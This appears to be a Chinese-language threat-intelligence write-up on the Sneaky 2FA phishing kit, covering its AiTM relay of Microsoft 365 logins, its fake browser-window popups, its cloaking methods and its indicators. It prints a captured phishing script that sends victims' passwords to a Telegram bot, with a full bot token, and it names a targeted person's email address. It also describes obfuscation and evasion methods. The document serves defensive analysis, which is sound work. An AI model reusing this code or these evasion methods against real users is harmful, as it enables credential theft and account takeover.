# [事件] Sneaky 2FA Telegram机器人驱动M365 AiTM与BitB伪造弹窗钓鱼

* **攻击类型**：密码框诱导（Telegram 机器人商业化运营的 AiTM 中间人凭证与 2FA 会话 Cookie 窃取、Browser-in-the-Browser / BitB 伪造微软官方地址栏弹窗、模糊微软背景图诱骗与控制流平坦化脱机 HTML 钓鱼）
* **活跃时间与地区**：2024 年 10 月—2025 年 11 月（Sekoia 于 2024 年 12 月在野捕获并溯源至 2024 年 10 月起流通；2025 年 11 月 Push Security 披露其新增 BitB 弹窗模块；同赛道高混淆 Telegram 外传 HTML 实样持续活跃至 2026 年 5 月） · 全球企业 Microsoft 365 用户与被入侵 WordPress 站点（约 **100 个**托管域名，多为客户自注册域名或被攻陷的合法站点，部分域名曾复用自 evilginx2 与 Greatness）。
  * **PhaaS 商业定价与洗钱抽成**：由犯罪服务 **Sneaky Log** 通过全自动 Telegram 机器人（`@SneakyLog_bot` 与工单支持机器人 `@SneakySupport_bot`）以 **\$200/月**（长周期订阅递减）售卖，价格略低于 Tycoon 2FA 与 Mamba 2FA；支持 BTC、USDT-TRC20、ETH、LTC 与 USDT-BEP2 五种加密货币支付，充值时系统性要求**额外多付 10%**（如购买 \$100 额度需付 \$110），且 USDT-TRC20/ETH 入账后均按约 **1% 折损**自动转出至疑似第三方洗钱地址池。
* **涉事软件与样本**：
  * **PhaaS 运营平台与核心组件**：**Sneaky 2FA / Sneaky Log**（部分 Microsoft API 认证中继源码复用自 2023 年 5 月—6 月间版本的 **W3LL Panel OV6**，含特征 UUID `9799cd88-6ea7-4cfc-aeb2-4dcb20034a03` 及 GuzzleHttp/Cookie 解析逻辑与模糊背景 PNG）。
  * **许可证校验与运营基础设施**：`sneakylog[.]store/api/key`（2024-09-03 注册）、`185.125.100[.]81/api/key`、`101.99.92[.]124`、`tesla-apply-job[.]com`；BitB 诱饵域 `previewdoc[.]us`；开放重定向跳板 `b.leadbi[.]com/l/44e234ab-9118-47ed-a1a1-ca66f913c271.html?next=...`。
  * **代表性钓鱼托管域与被入侵站点**：`highnationservices[.]com/n/`、`mysilverfox.com[.]my/00/`、`kagumigroup[.]id/wp-content/plugins/well/auth/`、`loginoffice365commonauth00000365user1153196333[.]empreendendocomgrafica[.]com`、`docuinshare[.]top`、`portalpowerfiles[.]top`、`storageorder[.]sbs`、`apppowerappsportals[.]top`、`ms-consulting-dom[.]fr` 等约百余域名；固定资源哈希：Base64 微软图标 favicon SHA-256 `5d91563b6acd54468ae282083cf9ee3d2c9b2daa45a8de9cb661c2195b9f6cbf`、透明背景色图 SHA-256 `8c4e78b1bc0a0923fccc0cd2d7ca06023b6ab15af079e6b19d7d5d2fddc5488d`。
  * **关联本地 Web 实样**：
    1. 定向瑞士律所 Excel 加密表钓鱼 HTML（归档名 `BLINV-67667466666.xlxs  (8).HtM`，`7,931` 字节，2024-08-14 捕获）：SHA-256 `92f42c59dadb796558920c6342f74b448e1deb257296cd1ae654a3165cfe689e`，硬编码目标邮箱 `urs[.]lustenberger@lgpartner[.]ch`，滥用 Google Firebase Storage（`png-images-481bb[.]appspot[.]com`）、`ip-api[.]com/json` 与 Telegram Bot `bot7197943662:...`（`chat_id: 6649335923`）；本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/Excel-TelegramBot-Targeted-Phish_92f42c59dadb_92f42c59dadb796558920c6342f74b448e1deb257296cd1ae654a3165cfe689e.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/Excel-TelegramBot-Targeted-Phish_92f42c59dadb7965.htm`。
    2. 高强度控制流平坦化 HTML 载荷（`CFF-Telegram-PhishKit`，`123,592` 字节）：SHA-256 `5a5e9db94cd200daa3901688ddb2a862f0a9bf96f6515d6a53b82e17dc5d6dcd`；本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/CFF-Telegram-PhishKit_5a5e9db94cd2_5a5e9db94cd200daa3901688ddb2a862f0a9bf96f6515d6a53b82e17dc5d6dcd.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/CFF-Telegram-PhishKit_5a5e9db94cd200da.html`。
    3. 同源控制流平坦化 HTML 载荷（`CFF-Telegram-PhishKit`，`136,936` 字节）：SHA-256 `a0e40b9c3895d8ce0283c07ece42dff634b9a13c882ab326eacb71f84961be35`；本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/CFF-Telegram-PhishKit_a0e40b9c3895_a0e40b9c3895d8ce0283c07ece42dff634b9a13c882ab326eacb71f84961be35.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/CFF-Telegram-PhishKit_a0e40b9c3895d8ce.html`。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：PDF 二维码附件、开放重定向与定向 HTML 附件投递

* **行为序列与强迫交互**：
  1. **PDF 二维码（Quishing）与开放重定向导流**：Sekoia 于 2024 年 12 月 10 日捕获的典型投递链中，攻击者利用 Sneaky Log 机器人配套售卖的 `"B2B Sender"` 群发工具与 `"Redirect & Attachment"` 模块投递名为 `Final Lien Waiver.pdf`（最终留置权放弃书）的邮件附件；文档内嵌恶意二维码，扫码后先经 `https://b.leadbi[.]com/l/44e234ab-9118-47ed-a1a1-ca66f913c271.html?next=hxxps://highnationservices[.]com/n/#victim[@]example[.]com` 开放重定向，最终携带 `Autograb` 预填邮箱参数（明文或 Base64 放在 `#` 片段后）跳转至部署在被攻陷 WordPress 站点（默认路径 `/auth/`）或自建域的 Sneaky 2FA 入口页。
  2. **2025 年 11 月文档预览诱饵页**：Push Security 披露的 BitB 变体中，受害者被诱骗点击访问如 `previewdoc[.]us` 等可疑域名，以期在线查看共享 PDF 文档。
  3. **关联本地 HTML 附件诱饵实样（`92f42c59`、`5a5e9db9`、`a0e40b9c`）**：在离线邮件附件分支中，攻击者向特定高价值靶标（如瑞士苏黎世律所合伙人）直接投递双扩展名错拼文件 `BLINV-67667466666.xlxs  (8).HtM`（`92f42c59`），或在 2026 年捕获的同类套件中投递静态 DOM 全空的 123–137 KB 控制流平坦化 HTML 载荷（`5a5e9db9`、`a0e40b9c`），借本地浏览器执行整数数组 XOR 解码后动态展开诱饵视图。
* **真实诱骗原话 / 界面文案**：

> **【PDF 诱饵附件名与 BitB 前置落地页按钮文案】**
> * PDF 诱饵附件名：`Final Lien Waiver.pdf`
> * BitB 文档查看诱饵按钮：`"Sign in with Microsoft"`（“使用 Microsoft 登录”，用于解锁查看 PDF 文档）
>
> **【关联本地 HTML 实样（92f42c59）标题与副标题】**
> * 页面标题：`"Protected File Sign In"`（“受保护文件登录”）
> * 诱饵正文：`"This File is Protected by ExcelOffice"`（“此文件受 ExcelOffice 保护”）、`"Please sign in to Cloud to access the file."`（“请登录云端以访问该文件。”）

![阶段 1 实景（本机实拍）：同序列 Web 脱机文档附件前置跳板（Secure Document Viewer 虚线卡片与蓝色查看按钮）实测界面参照](../../assets/samples/web/a7184bef3952_offline_browser.png)

#### 阶段 2：无害页重载、Cloudflare Turnstile 验证与恶意流量清洗

* **行为序列与强迫交互**：
  1. **美食无害占位页自动重载**：受害者访问目标 URL 后，首轮 `GET` 请求首先返回一个标题为 `"Gourmet Delights and Beverage"` 的美食主题无害 HTML 页面（内嵌轻量 `window.location.reload()`），将真实探测页隐藏在二次加载之后，以此迷惑单次静态抓取扫描器。
  2. **Cloudflare Turnstile 人机校验与随机验证标题**：二次请求返回嵌入 Base64 微软 Logo Favicon、微软配色半透明背景及 **Cloudflare Turnstile**（部分版本使用 reCAPTCHA）挑战的页面，HTML `<title>` 从 `"Verify your account"`、`"Confirm your identity"` 等 13 条身份核验词库中随机抽取。
  3. **反调试与 IP 清洗跳往维基百科**：若服务端检测到访问 IP 来自数据中心、云厂商、Bot、代理或 VPN，则立即借助匿名重定向服务 `https://href.li/?...`（剥离 HTTP Referer 头）将请求强制跳往随机微软词条维基百科页面（如 `Microsoft_365`、`Email`、`Client_access_license` 等 12 个词条）；页面同步注入反调试脚本禁用浏览器开发者工具（DevTools）。
  4. **150 位随机路径连续跳转**：通过 Turnstile 后，后台静默请求 `/?cf-turnstile-response=` → `/[a-zA-Z0-9]{150}/index?a=`（含邮箱参数与二次 CAPTCHA 校验）→ `/[a-zA-Z0-9]{150}/verify`，最终下发高仿微软认证页面。
* **真实诱骗原话 / 界面文案**：

> **【Sneaky 2FA Cloudflare Turnstile 过渡页随机 HTML 标题清单（13 种）】**
> * `"Verify your account"` / `"Verify your identity"` / `"Verify your credentials"` / `"Verify your informations"` / `"Verify your email"` / `"Verify your login"`
> * `"Confirm your account"` / `"Confirm your identity"` / `"Confirm your credentials"` / `"Confirm your information"` / `"Confirm your email"` / `"Confirm your login"`
> * `"Signin to your account"`

#### 阶段 3：模糊微软背景图诱导与 BitB 伪造浏览器地址栏登录弹窗

* **行为序列与强迫交互**：
  1. **模糊微软界面背景 + Autograb 预填邮箱**：`/verify` 返回的高仿微软登录页采用从 W3LL OV6 复用的**模糊化微软官方界面背景图**（包含 Outlook 收件箱、Excel 文件列表、OneDrive、SharePoint 与 Office 365 界面截图），制造“只需重新认证即可解锁背后模糊文档/邮件”的视觉紧迫感；同时服务端通过 `Autograb` 解析 URL 片段中的邮箱并直接预填进用户名框。源码层面利用空内联标签打断关键字（如 `N<a class="kzoNmrYqOS"></a>o a<a class="kzoNmrYqOS"></a>cc<a class="kzoNmrYqOS"></a>ou<a class="kzoNmrYqOS"></a>nt?` 与 `S<b></b>i<b></b>g<b></b>n in`），并将全部文本图像转 Base64 内联、掺入不可见垃圾数据对抗扫描。
  2. **2025 年 11 月新增 BitB 伪造浏览器弹窗**：在 Push Security 观测到的升级版本中，通过 Turnstile 后页面首先呈现“需登录微软账号以查看 PDF 文档”的 `"Sign in with Microsoft"` 按钮；用户点击后，页面并不打开真正的浏览器新窗口，而是使用 **HTML + CSS 在当前 DOM 内自绘高仿操作系统窗口边框与浏览器地址栏**（Browser-in-the-Browser，BitB），地址栏赫然显示逼真的微软官方登录 URL（如 `login.microsoftonline.com`），内部嵌入指向恶意服务器的 `iframe` 微软登录表单，彻底遮蔽浏览器真实恶意域名。
  3. **多轮报错逼真核验（关联本地实样 `92f42c59`）**：在本地捕获的同赛道定向瑞士律所样本 `92f42c59` 中，页面背景直接加载托管于 Google Firebase Storage 的模糊采购单图片与 Excel Logo，自动将目标律所合伙人邮箱填入输入框；受害者输入密码点击绿色 `"View"` 按钮后，前两次提交均故意清空 `#password` 输入框并展示 3 秒红色错误提示 `"Wrong password. Please try again."`，直至第三次提交才显示加载动画并重定向至 `microsoft.com` / `office.com` / `live.com` 消除疑心。
* **真实诱骗原话 / 界面文案**：

> **【Sneaky 2FA 高仿微软页面拆分混淆文案与 BitB 按钮】**
> * `"No account?"` / `"Sign in"`（HTML 源码内插空 `<a>` / `<b>` 标签拆分）
> * `"Sign in with Microsoft"`（BitB 弹窗前置按钮）
>
> **【关联本地实样（92f42c59）强制三次输密报错提示】**
> * `"Wrong password. Please try again."`（“密码错误，请重试。”——前两次提交强制触发并清空密码框）
> * `"Failed to submit form. Please try again."`（“提交表单失败，请重试。”）

![阶段 3 实景（报告原图）：Sekoia 报告披露的 Sneaky 2FA 伪造微软认证页所用 4 款模糊 Office 365 / OneDrive / Outlook / SharePoint 背景诱饵截图](../../assets/report_screenshots/p2_cred/www-sekoia-com-fc18f2e5fb_efb253eb.png)

![阶段 3 实景（本机实拍）：关联本地实样 92f42c59（ExcelOffice 保护页预填瑞士律所邮箱与 Password/View 表单）脱机渲染实拍](../../assets/samples/web/92f42c59dadb_offline_browser.png)

![阶段 3 实景（本机实拍）：同序列伪装 Microsoft Excel 模态框（Sign in with correct email credentials / Enter Password / View File）实测界面参照](../../assets/samples/web/5102722bb679_offline_browser.png)

#### 阶段 4：AiTM 直连微软 API 实时中继 2FA 与窃取会话 Cookie

* **行为序列与强迫交互**：
  1. **账密提交与可用 MFA 探测**：受害者在假登录页或 BitB 弹窗输入密码后，浏览器向 `/[a-zA-Z0-9]{150}/validate` 发起 `POST`（参数 `em=` 与 `pa=`）。服务端并非通过反向代理透传，而是**直接由钓鱼服务器 PHP 后端调用 Microsoft 365 认证 API**（复用 W3LL OV6 的 GuzzleHttp 与 Cookie 解析实现），探测并返回该账号可用的 MFA 方式：`verify_app`（Microsoft Authenticator）、`verify_code`（一次性动态口令）或 `verify_sms`（短信验证码）。
  2. **2FA 实时交互与数字匹配诱导**：前端向受害者展示对应的 2FA 验证界面（若为 Microsoft Authenticator，则向 `/validate` POST `em=&auth=verify_app` 后从服务端取回微软真实生成的数字匹配码并在假页上展示给受害者确认，随后轮询服务端认证状态直至通过）。
  3. **会话 Cookie 窃取与错误页掩饰收尾**：认证一旦通过，钓鱼服务器即刻捕获有效微软 365 会话 Cookie 回传给购买服务的攻击者（或在本地实样 `92f42c59` 中连同 `ip-api.com/json` 地理信息实时推入 Telegram 频道）；最终浏览器将受害者静默重定向至微软合法但报错的页面 `hxxps://outlook.office365[.]com/Encryption/ErrorPage.aspx?src=0&code=10&be=DM8PR09MB6088&fe=1`，使受害者误以为加密邮件/文档加载失败而未察觉账号已被接管。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外诱骗文案（认证完成后直接跳转至 Office 365 官方报错页掩饰）。

---

### 真实样本静态逆向与代码对抗特征

1. **Sneaky 2FA HTML 拆分标签混淆与 AiTM “不可能设备切换（Impossible Device Shift）”指纹（Sekoia 披露）**：
   * 伪造微软登录页 HTML 在静态文本词内插入无意义空标签与随机类名打断静态正则匹配：
   ```html
   N<a class="kzoNmrYqOS"></a>o a<a class="kzoNmrYqOS"></a>cc<a class="kzoNmrYqOS"></a>ou<a class="kzoNmrYqOS"></a>nt?
   S<b></b>i<b></b>g<b></b>n in
   ```
   * 服务端（复用 W3LL OV6 认证模块并绑定 `config.php` 许可证校验 `sneakylog[.]store/api/key`）直连微软认证接口时，每个接口硬编码了互相矛盾的 `User-Agent` 序列（同一次 `correlation ID` 登录流程在 10 分钟内从 iPhone iOS 13.2.3 Safari 跳变为 Windows Chrome 128、macOS Firefox 115 再跳变为 Windows Edge 128/129）：
     * `POST /login` → `Mozilla/5.0 (iPhone; CPU iPhone OS 13_2_3 like Mac OS X) ... Safari/604.1`
     * `POST /SAS/BeginAuth` → `Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/128.0.0.0 Safari/537.36`
     * `POST /SAS/ProcessAuth` → `Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/115.0`
     * `POST /SAS/EndAuth` → `Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Edg/128.0.0.0 OS/10.0.22635`
     * `POST /kmsi` → `Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Edg/129.0.0.0`

2. **关联本地 Web 实样 `92f42c59`（`7,931` 字节定向 Excel 钓鱼 HTML）实测脚本**：
   * 顶部硬编码靶向邮箱 `var assignDOCto = "urs.lustenberger@lgpartner.ch";`，加载 Firebase Storage 背景图与 Excel 图标，提交时先调 `http://ip-api.com/json` 补充国家/城市/IP，再直接向 Telegram Bot API 推送明文凭据，前两次提交强制清零 `#password` 并报错：
   ```javascript
   const ipResponse = await fetch('http://ip-api.com/json');
   const ipData = await ipResponse.json();
   const message = `Login attempt for ${email} with password ${password}. Location: Country: ${ipData.country}, City: ${ipData.city}, IP: ${ipData.query}`;
   const telegramAPI = 'https://api.telegram.org/bot7197943662:AAEUr6NBflyBbaty69NdwtA0DQgVrhyb7RI/sendMessage';
   // ...
   if (signInAttempts <= 2) {
       showError(errorContainer, 'Wrong password. Please try again.');
   }
   ```

3. **关联本地 Web 实样 `5a5e9db9`（`123,592` 字节）与 `a0e40b9c`（`136,936` 字节）控制流平坦化静态边界**：
   * 两份样本均为纯 HTML 文本（文件头 `3c68746d6c3e0d0a`），静态 DOM 完全空白——无 `<title>`、无 `<input type="password">`、无明文域名或 URL；脚本主体由大型 `while/switch` 控制流平坦化状态机（`_order` 分派表）及整数数组按位 XOR/字符码动态解码器构成（如 `5a5e9db9` 的 `parseTimerAll([67,77,77,80,65])` 与 `a0e40b9c` 的 `removeNodeTimeout([99,110,107,117,109])`），首尾片段仅可静态解出 `window.close()` 与 `window.moveTo(-10000,-10000)` 等窗口操控原语，真实界面与外传行为延迟至浏览器运行时解码展开。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Sneaky 2FA: exposing a new AiTM Phishing-as-a-Service - Sekoia](https://www.sekoia.com/blog/sneaky-2fa-exposing-a-new-aitm-phishing-as-a-service)
  * [Sneaky 2FA Phishing Kit Adds BitB Pop-ups - The Hacker News / Push Security](https://thehackernews.com/2025/11/sneaky-2fa-phishing-kit-adds-bitb-pop.html)
* **真实下载样本**：
  * 定向瑞士律所 Excel 钓鱼 HTML 实样：SHA-256 `92f42c59dadb796558920c6342f74b448e1deb257296cd1ae654a3165cfe689e` · 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/Excel-TelegramBot-Targeted-Phish_92f42c59dadb_92f42c59dadb796558920c6342f74b448e1deb257296cd1ae654a3165cfe689e.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/Excel-TelegramBot-Targeted-Phish_92f42c59dadb7965.htm`
  * 控制流平坦化 HTML 实样 1（`123,592` 字节）：SHA-256 `5a5e9db94cd200daa3901688ddb2a862f0a9bf96f6515d6a53b82e17dc5d6dcd` · 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/CFF-Telegram-PhishKit_5a5e9db94cd2_5a5e9db94cd200daa3901688ddb2a862f0a9bf96f6515d6a53b82e17dc5d6dcd.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/CFF-Telegram-PhishKit_5a5e9db94cd200da.html`
  * 控制流平坦化 HTML 实样 2（`136,936` 字节）：SHA-256 `a0e40b9c3895d8ce0283c07ece42dff634b9a13c882ab326eacb71f84961be35` · 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/CFF-Telegram-PhishKit_a0e40b9c3895_a0e40b9c3895d8ce0283c07ece42dff634b9a13c882ab326eacb71f84961be35.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/CFF-Telegram-PhishKit_a0e40b9c3895d8ce.html`
